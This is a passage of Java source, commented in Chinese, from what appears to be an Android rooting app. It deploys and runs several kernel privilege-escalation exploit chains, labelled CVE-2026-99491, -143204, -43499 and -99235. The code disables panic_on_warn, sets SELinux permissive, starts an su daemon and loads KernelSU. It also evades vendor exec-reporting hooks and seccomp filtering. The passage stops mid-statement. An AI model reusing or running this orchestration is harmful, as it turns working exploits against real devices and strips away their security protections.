                + "OUT=" + work + "/late-load.txt\n"
                + "export MGR_PKG='" + managerPkg + "'\n"
                + "export CVE99491_KSU_MANAGER='" + managerPkg + "'\n"
                + "export CVE99491_SPRAY_UDP=1\n"
                + "export CVE99491_KEEP_PERMISSIVE=1\n"
                + "export ALLOW_SHELL='" + (prefs.getBoolean("allow_shell", true) ? "--allow-shell" : "") + "'\n"
                + "export CVE99491_SHELL_CMD=\"OUT=" + work
                + "/late-load.txt sh " + work + "/late-load.sh\"\n"
                + "./tool --mode=real_cred --force-fire --spray 4096"
                + " --spread 4096 300 --profile ./profile.json --workdir "
                + work + "\n"
                + "echo TOOL_RC=$?\n";
        java.io.FileOutputStream fos = new java.io.FileOutputStream(runSh);
        try { fos.write(runText.getBytes("UTF-8")); } finally { fos.close(); }
        String src = dir.getAbsolutePath();
        /* Keep each Shizuku newProcess command short.  The old one-shot
         * deploy command was being cancelled with "Command cancelled by
         * user" before the tool ever started. */
        String[] preps = {
                "mkdir -p " + work,
                "cp '" + src + "/tool' " + work + "/tool",
                "cp '" + src + "/profile.json' " + work + "/profile.json",
                "cp '" + src + "/late-load.sh' " + work + "/late-load.sh",
                "cp '" + src + "/run.sh' " + work + "/run.sh",
                "chmod 755 " + work + "/tool " + work + "/late-load.sh "
                        + work + "/run.sh"
        };
        for (String pc : preps) {
            String out = "";
            for (int attempt = 0; attempt < 3; attempt++) {
                if (attempt > 0) Thread.sleep(500);
                out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc},
                        baseEnv, "/");
                if (!out.contains("Command cancelled by user")) break;
            }
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("99491 部署失败: " + out.trim());
        }
        /* 这台机（PYS110）panic_on_warn=1：99491 链里只要冒一条 WARN 内核就
         * 直接 panic 重启，而 uhidroot 的 tool 自己不管这件事。先读一次；能清就清。 */
        try {
            String v = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cat /proc/sys/kernel/panic_on_warn 2>&1"}, baseEnv, "/")
                    .replace("\r", "").replace("__EXIT__0", "").trim();
            append("[*] panic_on_warn = " + v);
            if (v.startsWith("1")) {
                String w = Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "echo 0 > /proc/sys/kernel/panic_on_warn 2>&1; "
                        + "cat /proc/sys/kernel/panic_on_warn 2>&1"}, baseEnv, "/")
                        .replace("\r", "").replace("__EXIT__0", "").trim();
                append("[*] 清 panic_on_warn: " + w);
                if (!w.endsWith("0"))
                    append("[!] panic_on_warn 清不掉（shell 无权）——99491 链一 WARN 就会重启");
            }
        } catch (Throwable t) {
            append("[!] 读 panic_on_warn 失败: " + t);
        }
        String launch = "";
        String bg = "setsid sh " + work + "/run.sh </dev/null > " + logPath
                + " 2>&1 & sleep 1; echo UHIDROOT_STARTED";
        for (int attempt = 0; attempt < 3; attempt++) {
            if (attempt > 0) Thread.sleep(500);
            launch = Shz.exec(new String[]{"/system/bin/sh", "-c", bg},
                    baseEnv, "/");
            if (!launch.contains("Command cancelled by user")) break;
        }
        append("[*] 启动 99491: " + launch.trim());
        if (!launch.contains("UHIDROOT_STARTED"))
            throw new Exception("99491 启动失败: " + launch.trim());
        String last = "";
        for (int i = 0; i < 180; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 200 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty())
                last = tail;
            /* 99491 一 WARN 就 panic：重启后 /data/local/tmp 还在但 Shizuku 没了，
             * 所以每轮都把这份 log 存进 App 私有目录，重启后还能导出。 */
            snapshotOneLog(logPath, baseEnv);
            if (tail.contains("TOOL_RC="))
                break;
        }
        return last;
    }

    private String runUar(String[] baseEnv, String profileAsset) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        File dir = new File(getExternalFilesDir(null), "cve143204");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        boolean is54254 = profileAsset.contains("pfum10");
        boolean isB1dShell = "profile_b1d_uar_cve143204.json".equals(profileAsset);
        File exe = copyAsset(is54254 ? "uar_pfum10"
                : (isB1dShell ? "uar_b1d" : "uar_op15"),
                new File(dir, "uar"));
        File prof = copyAsset(profileAsset, new File(dir, "profile.json"));
        String work = "/data/local/tmp/cve143204";
        String logPath = "/data/local/tmp/cve143204.log";
        java.util.List<String> preps = new java.util.ArrayList<String>();
        preps.add("mkdir -p " + work);
        preps.add("cp '" + exe.getAbsolutePath() + "' " + work + "/uar");
        preps.add("cp '" + prof.getAbsolutePath() + "' " + work + "/profile.json");
        preps.add("chmod 755 " + work + "/uar");
        /* 143204 late-load needs /data/local/tmp/ksyms_raw.txt (link-time
         * symbols, one "addr name" per line; the exploit adds the KASLR
         * slide).  Only the 17.0.2.301 build ships one so far. */
        if ("profile_op15_171_cve143204.json".equals(profileAsset)) {
            File ksyms = copyAsset("ksyms_raw_op15_171.txt",
                    new File(dir, "ksyms_raw.txt"));
            preps.add("cp '" + ksyms.getAbsolutePath()
                    + "' /data/local/tmp/ksyms_raw.txt");
            preps.add("chmod 644 /data/local/tmp/ksyms_raw.txt");
        }
        if (is54254) {
            File ksyms = copyAsset("ksyms_raw_pfum10.txt",
                    new File(dir, "ksyms_raw.txt"));
            preps.add("cp '" + ksyms.getAbsolutePath()
                    + "' /data/local/tmp/ksyms_raw.txt");
            preps.add("chmod 644 /data/local/tmp/ksyms_raw.txt");
        }
        if (isB1dShell) {
            File ksyms = copyAsset("ksyms_raw_b1d.txt",
                    new File(dir, "ksyms_raw.txt"));
            preps.add("cp '" + ksyms.getAbsolutePath()
                    + "' /data/local/tmp/ksyms_raw.txt");
            preps.add("chmod 644 /data/local/tmp/ksyms_raw.txt");
        }
        for (String pc : preps) {
            String out = "";
            /* 无线 ADB 偶发 Connection reset：重试（exec 内部会 mDNS 重新
             * 找端口），不要一次 reset 就把整条链判死。 */
            for (int attempt = 0; attempt < 4; attempt++) {
                out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc}, baseEnv, "/");
                if (!out.contains("__ERR__") && out.contains("__EXIT__0")) break;
                if (attempt < 3) Thread.sleep(800);
            }
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("143204 部署失败: " + out.trim());
        }
        String env = "UAR_MANAGER='" + managerPkg + "' UAR_UNLOAD_GUARD=1"
                + (isB1dShell ? " UAR_SKIP_VIVO_GATE=1" : "")
                + " CVE143204_PROFILE='" + work + "/profile.json'";
        String bg = "( " + env + " setsid '" + work + "/uar' --profile '" + work + "/profile.json'"
                + " </dev/null > " + logPath + " 2>&1;"
                + " echo UAR_RC=$? >> " + logPath + " ) & sleep 1; echo UAR_STARTED";
        String launch = "";
        for (int attempt = 0; attempt < 4; attempt++) {
            launch = Shz.exec(new String[]{"/system/bin/sh", "-c", bg}, baseEnv, "/");
            if (launch.contains("UAR_STARTED")) break;
            if (attempt < 3) Thread.sleep(800);
        }
        append("[*] 启动 143204: " + launch.trim());
        if (!launch.contains("UAR_STARTED"))
            throw new Exception("143204 启动失败: " + launch.trim());
        String last = "";
        for (int i = 0; i < 180; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 240 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty()) last = tail;
            if (tail.contains("UAR_RC=") || tail.contains("GATE_FAIL")
                    || tail.contains("LEAK_FAIL")
                    || tail.contains("LATE_LOAD_END")) break;
        }
        return last;
    }

    /** CVE-2026-143204, 6.18.21 UMH chain (profile driven).
     *  Runs in the app's own uid (untrusted_app) straight from the native
     *  library dir: the 6.18 chain was verified in app context, and the
     *  engine needs neither Shizuku nor a shell.  The old Shizuku path is
     *  kept only as a fallback when the native copy cannot be executed. */
    private String runUar61821(String[] baseEnv, String profileAsset) throws Exception {
        /* 6.12.69 b1d：Shizuku 可用就走 shell 域链（cred 写 + ksud late-load，
         * 对应附件报告里的 uar）；只能在“部署/启动失败”这种还没触发漏洞的阶段
         * 回退应用内 UMH 链——引擎一旦跑起来，失败后必须重启再换链。 */
        if (Shz.ready() && "profile_b1d_umh_cve143204.json".equals(profileAsset)) {
            try {
                append("[*] 143204：Shizuku 可用 → shell 域链（UAR_SKIP_VIVO_GATE=1）");
                return runUar(baseEnv, "profile_b1d_uar_cve143204.json");
            } catch (Throwable t) {
                append("[!] shell 域 143204 部署/启动失败，回退应用内 UMH 链: " + t);
            }
        }
        File work = new File(getFilesDir(), "uar61821");
        if (!work.exists() && !work.mkdirs()) throw new Exception("mkdir " + work);
        File prof = copyAsset(profileAsset, new File(work, "profile.json"));
        String libDir = getApplicationInfo().nativeLibraryDir;
        File exe = new File(libDir, "libuar61821.so");
        File helper = new File(libDir, prefs.getBoolean("allow_shell", true)
                ? "libumh_helper.so" : "libumh_helper_noas.so");
        if (exe.isFile() && helper.isFile()) {
            try {
                return runUar61821InApp(exe, helper, prof, work);
            } catch (Throwable t) {
                append("[!] 应用内执行失败，回退 Shizuku: " + t);
            }
        }
        return runUar61821ViaShell(baseEnv, profileAsset);
    }

    private String runUar61821InApp(File exe, File helper, File prof, File work)
            throws Exception {
        final File marker = new File(work, "ksu_marker.txt");
        final File logFile = new File(work, "run.log");
        try { marker.delete(); } catch (Throwable ignored) {}

        ProcessBuilder pb = new ProcessBuilder(
                exe.getAbsolutePath(),
                "--profile", prof.getAbsolutePath(),
                "--helper", helper.getAbsolutePath(),
                "--marker", marker.getAbsolutePath());
        java.util.Map<String, String> env = pb.environment();
        env.put("PATH", "/system/bin:/system/xbin");
        env.put("HOME", "/");
        env.put("UAR_MANAGER", managerPkg);
        env.put("UAR_KSU_PKG", managerPkg);
        env.put("GATE_ATTEMPTS", "8");
        env.put("LEAK_ATTEMPTS", "32");
        env.put("UAR_UNLOAD_GUARD", "1");
        env.put("CVE143204_PROFILE", prof.getAbsolutePath());
        /* app 进程带 zygote 的 seccomp 过滤：rseq(293) 不在 bionic 白名单里，
         * 静态 glibc 一进 main 就调它会被 TRAP 成 SIGSYS(159)。关掉 rseq。 */
        env.put("GLIBC_TUNABLES", "glibc.pthread.rseq=0");
        env.put("ALLOW_SHELL", prefs.getBoolean("allow_shell", true) ? "--allow-shell" : "");
        /* decoy 风暴：6144 对里只要有 1 对没看到 OOO 就判 incomplete 直接
         * 放弃 victim。放宽等待时间与重发轮次（引擎里 DECOY_RETRY 会重发 B
         * 到缺失的对上）。 */
        env.put("DECOY_WAIT_MS", "60000");
        env.put("DECOY_RETRY_ROUNDS", "8");
        pb.redirectErrorStream(true);

        append("[*] 143204 引擎：应用内直接执行（无需 Shizuku/shell）");
        append("[*] 引擎: " + exe.getAbsolutePath() + " (" + exe.length() + "B, exec="
                + exe.canExecute() + "), profile=" + prof.getAbsolutePath());
        /* 自检：只加载 profile 就退出，用来确认 app 上下文能 exec 引擎。 */
        try {
            String chk = runCapture(new String[]{exe.getAbsolutePath(),
                    "--profile", prof.getAbsolutePath(), "--check"}, 8000);
            append("[*] 引擎自检: " + (chk.trim().isEmpty() ? "(无输出)" : chk.trim()));
        } catch (Throwable t) {
            append("[!] 引擎自检失败: " + t);
        }
        final long t0 = System.currentTimeMillis();
        final Process p = pb.start();
        final StringBuilder sb = new StringBuilder();
        final java.io.FileOutputStream fos = new java.io.FileOutputStream(logFile);
        Thread rd = new Thread(new Runnable() {
            @Override public void run() {
                try {
                    java.io.BufferedReader br = new java.io.BufferedReader(
                            new java.io.InputStreamReader(p.getInputStream()), 8192);
                    String line;
                    while ((line = br.readLine()) != null) {
                        synchronized (sb) {
                            sb.append(line).append('\n');
                            if (sb.length() > 400000) sb.delete(0, 200000);
                        }
                        try { fos.write((line + "\n").getBytes("UTF-8")); }
                        catch (Throwable ignored) {}
                    }
                } catch (Throwable ignored) {}
                try { fos.close(); } catch (Throwable ignored) {}
            }
        });
        rd.setDaemon(true);
        rd.start();

        String tail = "";
        for (int i = 0; i < 420; i++) {
            Thread.sleep(2000);
            synchronized (sb) { tail = sb.toString(); }
            if (tail.contains("UAR_RC=") || tail.contains("PAUSE_RETAIN")
                    || tail.contains("KEEPER_UNAVAILABLE")
                    || tail.contains("PROFILE_LOAD_FAILED")
                    || tail.contains("PROFILE_RUNTIME_FAILED")
                    || tail.contains("UMH_HELPER_DONE")
                    || tail.contains("UAR_DONE_EXIT")) break;
            boolean alive = true;
            try { p.exitValue(); alive = false; }
            catch (IllegalThreadStateException e) { alive = true; }
            if (!alive) {
                Thread.sleep(500);
                synchronized (sb) { tail = sb.toString(); }
                break;
            }
        }
        int rc = -1;
        boolean ended = false;
        try { rc = p.exitValue(); ended = true; } catch (Throwable ignored) {}
        long ms = System.currentTimeMillis() - t0;
        append("[*] 143204 引擎: 输出 " + tail.length() + " 字节，用时 " + (ms / 1000)
                + "s，退出码=" + (ended ? String.valueOf(rc) : "仍在运行"));
        if (tail.trim().isEmpty())
            append("[!] 引擎无任何输出 —— 可能是 exec 被拒/进程被信号杀死，见上方自检结果");
        return tail;
    }

    /** 同步跑一个短命令，返回合并后的 stdout+stderr（带超时）。 */
    private String runCapture(String[] argv, long timeoutMs) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(argv);
        pb.environment().put("GLIBC_TUNABLES", "glibc.pthread.rseq=0");
        pb.redirectErrorStream(true);
        final Process p = pb.start();
        final StringBuilder sb = new StringBuilder();
        Thread rd = new Thread(new Runnable() {
            @Override public void run() {
                try {
                    java.io.BufferedReader br = new java.io.BufferedReader(
                            new java.io.InputStreamReader(p.getInputStream()));
                    String line;
                    while ((line = br.readLine()) != null) sb.append(line).append('\n');
                } catch (Throwable ignored) {}
            }
        });
        rd.setDaemon(true);
        rd.start();
        long end = System.currentTimeMillis() + timeoutMs;
        while (System.currentTimeMillis() < end) {
            try { p.exitValue(); break; } catch (Throwable ignored) {}
            Thread.sleep(100);
        }
        try { p.destroy(); } catch (Throwable ignored) {}
        rd.join(1000);
        String out = sb.toString();
        if (out.trim().isEmpty()) {
            try { out = out + "exit=" + p.exitValue(); } catch (Throwable ignored) {}
        }
        return out;
    }

    private String runUar61821ViaShell(String[] baseEnv, String profileAsset) throws Exception {
        File dir = new File(getExternalFilesDir(null), "cve143204_61821");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        File exe = copyAsset("uar61821", new File(dir, "uar61821"));
        File helper = copyAsset(prefs.getBoolean("allow_shell", true)
                ? "umh_ksu_helper" : "umh_ksu_helper_noas",
                new File(dir, "umh_ksu_helper"));
        File prof = copyAsset(profileAsset, new File(dir, "profile.json"));
        String work = "/data/local/tmp/cve143204_61821";
        String logPath = "/data/local/tmp/cve143204_61821.log";
        String[] preps = {
                "mkdir -p " + work,
                "cp '" + exe.getAbsolutePath() + "' " + work + "/uar61821",
                "cp '" + helper.getAbsolutePath() + "' " + work + "/umh_ksu_helper",
                "cp '" + prof.getAbsolutePath() + "' " + work + "/profile.json",
                "chmod 755 " + work + "/uar61821 " + work + "/umh_ksu_helper"
        };
        for (String pc : preps) {
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc}, baseEnv, "/");
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("143204-61821 部署失败: " + out.trim());
        }
        String env = "UAR_MANAGER='" + managerPkg + "' UAR_KSU_PKG='" + managerPkg + "'"
                + " GATE_ATTEMPTS=8 LEAK_ATTEMPTS=32"
                + " UAR_UNLOAD_GUARD=1"
                + " ALLOW_SHELL='" + (prefs.getBoolean("allow_shell", true) ? "--allow-shell" : "") + "'"
                + " CVE143204_PROFILE='" + work + "/profile.json'";
        String bg = "( " + env + " setsid '" + work + "/uar61821'"
                + " --profile '" + work + "/profile.json'"
                + " --helper '" + work + "/umh_ksu_helper'"
                + " --marker '" + work + "/ksu_marker.txt'"
                + " </dev/null > " + logPath + " 2>&1;"
                + " echo UAR_RC=$? >> " + logPath + " ) & sleep 1; echo UAR_STARTED";
        String launch = Shz.exec(new String[]{"/system/bin/sh", "-c", bg}, baseEnv, "/");
        append("[*] 启动 143204-61821: " + launch.trim());
        if (!launch.contains("UAR_STARTED"))
            throw new Exception("143204-61821 启动失败: " + launch.trim());
        String last = "";
        for (int i = 0; i < 420; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 240 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty()) last = tail;
            if (tail.contains("UAR_RC=") || tail.contains("PAUSE_RETAIN")
                    || tail.contains("KEEPER_UNAVAILABLE")
                    || tail.contains("PROFILE_LOAD_FAILED")
                    || tail.contains("PROFILE_RUNTIME_FAILED")
                    || tail.contains("UMH_HELPER_DONE")
                    || tail.contains("UAR_DONE_EXIT")) break;
        }
        return last;
    }

    /* OPPO A96 5G (PFUM10 / 5.4.254 qgki g977b99b1fbb9) 的 CVE-2026-43499 链：
     * BakaSU-PostLock (poisongod) 的 pfum10c48 target，产物 preload.so。
     * 用法与上游 README 一致：
     *   LD_PRELOAD=/data/local/tmp/preload.so /system/bin/toybox id
     * constructor 里跑完 GhostLock（pselect futex → ashmem fops → pipe phys R/W）
     * → 自提权（SELinux permissive）→ 起 /data/local/tmp/su daemon + 写入
     * /data/local/tmp/ksud 并 ksud late-load --allow-shell --package-name <manager>
     * （-P 包名），输出落在 /data/local/tmp/ksud.preload.log、su.log。 */
    private String runBakaSU(String[] baseEnv, Option opt) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        String lib = (opt != null && opt.lib != null && opt.lib.length() > 0)
                ? opt.lib : "libpfum10gl.so";
        String work = "/data/local/tmp";
        String logPath = work + "/pfum10_preload.log";
        String ksudLog = work + "/ksud.preload.log";
        String suLog = work + "/su.log";
        /* 包装 subshell 的 pid：用来分辨“preload 卡住”和“整个 subshell 被连带杀”。 */
        String wrapPid = work + "/pfum10_wrap.pid";
        String deploy = Shz.exec(new String[]{"/system/bin/sh", "-c",
                "cp '" + nativeDir + "/" + lib + "' " + work + "/preload.so"
                        + " && chmod 755 " + work + "/preload.so"
                        + " && rm -f " + logPath + " " + ksudLog + " " + suLog
                        + " " + wrapPid
                        + " && ls -l " + work + "/preload.so"}, baseEnv, "/");
        append("[*] BakaSU preload.so 已部署: " + deploy.replace("__EXIT__", "").trim());
        if (deploy.contains("__ERR__"))
            throw new Exception("preload 部署失败: " + deploy.trim());
        String cmd = "( echo $$ > " + wrapPid + ";"
                + " trap 'echo PRELOAD_SIG=HUP >> " + logPath + "' HUP;"
                + " trap 'echo PRELOAD_SIG=TERM >> " + logPath + "' TERM;"
                + " trap 'echo PRELOAD_SIG=INT >> " + logPath + "' INT;"
                + " LD_PRELOAD=" + work + "/preload.so"
                + " KSUD_PACKAGE=" + managerPkg
                + " KS_PSELECT_SHIFT=-1"
                + " setsid /system/bin/toybox id </dev/null > " + logPath + " 2>&1;"
                + " echo PRELOAD_RC=$? >> " + logPath + " ) & sleep 1; echo PRELOAD_STARTED";
        String launch = Shz.exec(new String[]{"/system/bin/sh", "-c", cmd}, baseEnv, "/");
        append("[*] 启动 GhostLock(preload): " + launch.trim());
        if (!launch.contains("PRELOAD_STARTED"))
            throw new Exception("preload 启动失败: " + launch.trim());
        String tail = "";
        boolean rc = false;
        /* 上游 prepare_good_kernel_page 的 FOPS 模式重试 72 次、每次约 20 秒
         * （实测 PFUM10：retry 20/72 用了 ~6 分钟），最长约 24 分钟，这里等满
         * 1800 秒；轮询间隔 5 秒。 */
        for (int i = 0; i < 360; i++) {
            Thread.sleep(5000);
            tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 80 " + logPath + " 2>/dev/null; echo ---KSUD---;"
                            + " tail -n 30 " + ksudLog + " 2>/dev/null; echo ---SU---;"
                            + " tail -n 10 " + suLog + " 2>/dev/null"}, baseEnv, "/");
            if (tail.contains("PRELOAD_RC=")) rc = true;
            boolean done = tail.contains("installer process finished")
                    || tail.contains("embedded ksud daemon started")
                    || tail.contains("su daemon started pid=")
                    || tail.contains("did not find usable nonzero source pointers");
            if (done) break;
            if (rc && i > 0) break;
            if (!rc) {
                /* 分辨两种情况：preload 进程还在（卡在 D/R 态、wchan 能看出来）
                 * vs 整条 ( ) subshell 被连带杀掉（PRELOAD_RC 的 echo 没机会跑）。
                 * 包装 subshell 启动时把 $$ 写到 pfum10_wrap.pid，并装了 HUP/TERM 的 trap。 */
                String alive = Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "P=$(pidof ks_preload 2>/dev/null); W=$(cat " + wrapPid + " 2>/dev/null);"
                                + " echo PRELOAD_PID=[$P] WRAP_PID=[$W];"
                                + " for x in $P $W; do"
                                + "  if [ -d /proc/$x ]; then"
                                + "   st=$(sed 's/.*) //' /proc/$x/stat 2>/dev/null | cut -d' ' -f1);"
                                + "   echo \"PROC $x state=$st wchan=$(cat /proc/$x/wchan 2>/dev/null) comm=$(cat /proc/$x/comm 2>/dev/null)\";"
                                + "  else echo \"PROC $x GONE\"; fi;"
                                + " done"}, baseEnv, "/");
                boolean preloadAlive = !alive.contains("PRELOAD_PID=[]");
                boolean wrapAlive = !alive.contains("WRAP_PID=[]") && !alive.contains(" GONE");
                if (!preloadAlive) {
                    append("[!] ks_preload 进程已不在（日志里也没有 PRELOAD_RC）"
                            + (wrapAlive ? "，但包装 subshell 还在" : "，包装 subshell 也不在")
                            + " → 被 kill 或崩了，停止等待。");
                    append("    " + alive.replace("\n", " ").trim());
                    break;
                }
                if (i == 0 || i % 12 == 0)
                    append("[diag] " + alive.replace("\n", " ").trim());
            }
            if (i > 0 && i % 12 == 0)
                append("[*] BakaSU preload 仍在执行，已等待 " + (i * 5) + " 秒…");
        }
        return "[*] BakaSU preload 输出:\n" + tail;
    }

    private String runGhostlock(String[] baseEnv, Option opt) throws Exception {
        String nativeDir = getApplicationInfo().nativeLibraryDir;
        File dir = new File(getExternalFilesDir(null), "ghostlock49");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        String profileAsset = (opt != null && opt.arg != null && !opt.arg.isEmpty())
                ? opt.arg : "profile_pcam00_4.9.227.priv1";
        File profile = copyAsset(profileAsset,
                new File(dir, "profile.priv1"));
        String work = "/data/local/tmp/ghostlock49";
        String logPath = "/data/local/tmp/ghostlock49.log";
        String ksuLog = "/data/local/tmp/ghostlock49_ksu.log";
        String ksud = "";
        try {
            ksud = getPackageManager().getApplicationInfo(managerPkg, 0)
                    .nativeLibraryDir + "/libksud.so";
        } catch (Throwable ignored) {}
        String[] preps = {
                "mkdir -p " + work,
                "cp '" + profile.getAbsolutePath() + "' " + work + "/profile.priv1",
                "chmod 644 " + work + "/profile.priv1"
        };
        for (String pc : preps) {
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc}, baseEnv, "/");
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("GhostLock 部署失败: " + out.trim());
        }
        String env = "LSPRIVILEGE_HOME='" + work + "' LSPRIVILEGE_KSU_LOG='" + ksuLog + "'";
        if (!ksud.isEmpty()) env += " LSPRIVILEGE_KSUD='" + ksud + "'";
        /* MTK 版 oplus_secure_guard 带 execveat 上报钩子（arch/arm64/kernel/
         * secureguard/rootguard/oplus_exec_hook.c）。进程自身镜像在
         * /data/app/...（非 /data/local/tmp）时，任何 exec 都会命中：
         * uid!=0 → execve_report（“安全警告”+15 秒重启），uid==0 →
         * execve_block+EPERM（ksud 起不来）。把引擎拷到 /data/local/tmp 再跑，
         * 该前缀只做 root_check 不上报；ksud 也拷一份过去，避免 root 态 exec
         * /data/app/.../libksud.so 被 execve_block。 */
        boolean sgHook = hasSecureguardExecHook(baseEnv);
        String runDir = nativeDir;
        String runName = "libghostlock49.so";
        if (sgHook) {
            String out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cp '" + nativeDir + "/libghostlock49.so' /data/local/tmp/libghostlock49.so"
                            + " && chmod 755 /data/local/tmp/libghostlock49.so"
                            + " && ls -l /data/local/tmp/libghostlock49.so"}, baseEnv, "/");
            append("[*] 检测到 secureguard exec 钩子 → GhostLock 改到 /data/local/tmp 运行: "
                    + out.replace("__EXIT__", "").trim());
            runDir = "/data/local/tmp";
            if (!ksud.isEmpty()) {
                String cout = Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "cp '" + ksud + "' /data/local/tmp/ksud && chmod 755 /data/local/tmp/ksud"},
                        baseEnv, "/");
                if (cout.contains("__EXIT__0")) {
                    env = "LSPRIVILEGE_HOME='" + work + "' LSPRIVILEGE_KSU_LOG='" + ksuLog
                            + "' LSPRIVILEGE_KSUD='/data/local/tmp/ksud'";
                }
            }
        }
        String extra = (opt != null && "test".equals(opt.payload)) ? " --force-attack" : "";
        String bg = "( " + env + " setsid '" + runDir + "/" + runName + "'"
                + " --load-prebuilt-profile '" + work + "/profile.priv1'"
                + extra
                + " </dev/null > " + logPath + " 2>&1;"
                + " echo GHOSTLOCK49_RC=$? >> " + logPath + " ) & sleep 1; echo GHOSTLOCK49_STARTED";
        String launch = Shz.exec(new String[]{"/system/bin/sh", "-c", bg}, baseEnv, "/");
        append("[*] 启动 GhostLock: " + launch.trim());
        if (!launch.contains("GHOSTLOCK49_STARTED"))
            throw new Exception("GhostLock 启动失败: " + launch.trim());
        String last = "";
        for (int i = 0; i < 180; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 240 " + logPath + " 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty()) last = tail;
            if (tail.contains("GHOSTLOCK49_RC=")) break;
        }
        return last;
    }

    /**
     * 5.15.197 的 CVE-2026-99235 链：tracefs hist UAF -> static_call 8 字节写。
     * 引擎、profile 和管理器 LKM 由 App 推送到 /data/local/tmp/x99235。
     */
    private String runCve99235_515(String[] baseEnv, Option opt) throws Exception {
        String work = "/data/local/tmp/x99235";
        File dir = new File(getExternalFilesDir(null), "cve99235_515");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        File engine = copyAsset(opt.lib, new File(dir, "ek99235-spin"));
        File profile = copyAsset(opt.arg, new File(dir, "ek99235.profile"));
        File ko = copyAsset(opt.payload, new File(dir, "mgr.ko"));

        String ksudSrc = "";
        try {
            String libDir = getPackageManager()
                    .getApplicationInfo(managerPkg, 0).nativeLibraryDir;
            for (String n : new String[]{"libksud.so", "librgslxhhgys.so"}) {
                File f = new File(libDir, n);
                if (f.isFile()) { ksudSrc = f.getAbsolutePath(); break; }
            }
        } catch (Throwable ignored) {}

        List<String> preps = new ArrayList<String>();
        preps.add("mkdir -p " + work);
        preps.add("cp '" + engine.getAbsolutePath() + "' " + work + "/ek99235-spin");
        preps.add("cp '" + profile.getAbsolutePath() + "' " + work + "/ek99235.profile");
        preps.add("cp '" + ko.getAbsolutePath() + "' " + work + "/mgr.ko");
        preps.add("chmod 755 " + work + "/ek99235-spin");
        preps.add("chmod 644 " + work + "/ek99235.profile " + work + "/mgr.ko");
        if (!ksudSrc.isEmpty())
            preps.add("cp '" + ksudSrc + "' " + work + "/ksud-mgr");
        for (String pc : preps) {
            String out = "";
            for (int attempt = 0; attempt < 3; attempt++) {
                if (attempt > 0) Thread.sleep(500);
                out = Shz.exec(new String[]{"/system/bin/sh", "-c", pc}, baseEnv, "/");
                if (!out.contains("Command cancelled by user")) break;
            }
            if (out.contains("__ERR__") || !out.contains("__EXIT__0"))
                throw new Exception("99235 部署失败: " + out.trim());
        }

        String env = "PATH=/system/bin:/system/xbin:/data/adb/ksu/bin HOME=/ "
                + "EK_FAST=1 EK_TIMING=1 EK_KO=" + work + "/mgr.ko "
                + "EK_MGR='" + managerPkg + "' "
                + (ksudSrc.isEmpty() ? "" : "EK_KSUD_SRC=" + work + "/ksud-mgr ")
                + "EK_SCHEME='cve-2026-99235' EK_PROFILE=" + work + "/ek99235.profile "
                + "EK_RUNTIME=" + work + "/ek99235.runtime "
                + "EK_EVENTS=" + work + "/events.log";
        String mkCmd = "cd " + work + " && rm -f run.log mk.log started ek99235.runtime events.log; "
                + env + " timeout 180 ./ek99235-spin mkprofile auto > mk.log 2>&1; "
                + "echo MK_RC=$? >> mk.log";
        String mkOut = Shz.exec(new String[]{"/system/bin/sh", "-c", mkCmd}, baseEnv, "/");
        append(mkOut);
        String mkLog = Shz.exec(new String[]{"/system/bin/sh", "-c",
                "tail -n 80 " + work + "/mk.log"}, baseEnv, "/");
        append(mkLog);
        if (!mkLog.contains("MK_RC=0")) {
            append("[-] 99235 mkprofile 失败");
            return mkLog;
        }

        String runCmd = "cd " + work + " && " + env
                + " setsid ./ek99235-spin run > run.log 2>&1 < /dev/null & "
                + "echo CVE99235_STARTED";
        String launch = Shz.exec(new String[]{"/system/bin/sh", "-c", runCmd}, baseEnv, "/");
        append("[*] 启动 5.15 99235: " + launch.trim());
        if (!launch.contains("CVE99235_STARTED"))
            throw new Exception("99235 启动失败: " + launch.trim());

        String last = "";
        for (int i = 0; i < 120; i++) {
            Thread.sleep(2000);
            String tail = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "tail -n 160 " + work + "/run.log 2>/dev/null"}, baseEnv, "/");
            if (!tail.contains("__ERR__") && !tail.trim().isEmpty()) last = tail;
            if (tail.contains("@@EV verify done")
                    || tail.contains("ksu: done uid=")
                    || tail.contains("ABORT")
                    || tail.contains("failed")
                    || tail.contains("FAIL")
                    || tail.contains("ERROR")) break;
        }
        boolean ok = last.contains("@@EV verify done") || last.contains("ksu: done uid=");
        if (!ok) {
            Shz.exec(new String[]{"/system/bin/sh", "-c",
